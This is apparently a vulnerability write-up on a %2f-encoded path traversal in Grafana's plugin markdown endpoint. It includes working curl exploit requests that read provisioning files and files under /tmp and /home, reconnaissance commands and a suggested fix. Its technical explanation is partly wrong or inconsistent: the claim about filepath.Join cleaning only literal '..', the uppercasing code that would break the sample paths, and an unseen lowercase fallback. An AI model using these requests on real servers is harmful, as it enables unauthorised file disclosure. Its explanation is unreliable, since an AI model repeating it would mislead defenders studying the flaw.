# Grafana Plugin Markdown API Path Traversal via %2f Encoding Bypass

## Overview

Grafana `GetPluginMarkdown` API (`/api/plugins/:pluginId/markdown/:name`) vulnerable in 8.3.1 and earlier. `:name` gets `.md` appended, joined to plugin dir via Go's `filepath.Join` without sanitization. HTTP router decodes `%2f` → `/` before `filepath.Join` → traversal survives.

Any auth user with `VIEWER`+ reads arbitrary `.md` files. Constrained to `.md` only (extension always appended) → **P3**.

---

## Indicators of Vulnerability

- Grafana ≤8.3.1 (check `/api/health`)
- Valid plugin ID installed (`alertlist`, `graph`, `table`) — required as base
- Any auth session (VIEWER sufficient)

```bash
curl -s http://target.example.com:3000/api/health | jq .version
curl -s http://target.example.com:3000/api/plugins -u viewer_user:password | jq '.[].id'
```

---

## How It Works

```go
func (hs *HTTPServer) pluginMarkdown(ctx context.Context, pluginId string, name string) ([]byte, error) {
    plugin, exists := hs.pluginStore.Plugin(ctx, pluginId)
    // name is unsanitized user input
    path := filepath.Join(plugin.PluginDir, fmt.Sprintf("%s.md", strings.ToUpper(name)))
    // nolint:gosec annotation was present but incorrect
    data, err := ioutil.ReadFile(path)
    return data, nil
}
```

`filepath.Join` cleans literal `..` only — when router decodes `%2f` first, traversal survives as real `/`.

---

## Example Requests

```bash
# Read /tmp/foo.md via alertlist plugin
curl http://target.example.com:3000/api/plugins/alertlist/markdown/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2ftmp%2ffoo \
    -u viewer_user:password

# Provisioning config file
curl http://target.example.com:3000/api/plugins/alertlist/markdown/..%2f..%2f..%2f..%2fetc%2fgrafana%2fprovisioning%2fdashboards%2fdefault \
    -u viewer_user:password

# Home directory README
curl http://target.example.com:3000/api/plugins/alertlist/markdown/..%2f..%2f..%2f..%2fhome%2fuser%2fREADME \
    -u viewer_user:password
```

Note: only `.md` files returned — extension always appended server-side.

---

## Validation and Impact

Success: raw `.md` contents in body, `200 OK`. Non-`.md` → `404`.

- Sensitive file disclosure — docs with creds, provisioning, internal notes
- Privilege boundary bypass — VIEWER reads files accessible only to server process
- Low-noise — request looks like legitimate plugin doc fetch

```bash
docker run -d -p 3000:3000 grafana/grafana-oss:8.3.1
```

---

## Key Takeaways

- **`%2f` bypasses Go `filepath.Join`** — cleans literal `..` only; router decodes `%2f` first → traversal survives
- **Extension enforcement = partial control, not security** — `.md` constrains type but sensitive content in `.md` still disclosable
- **Case-folding broadens surface** — uppercase + lowercase fallback
- **Least-privilege auth insufficient** — any valid session exploits
- **Fix:** validate resolved absolute path begins with `plugin.PluginDir` after `filepath.Join`
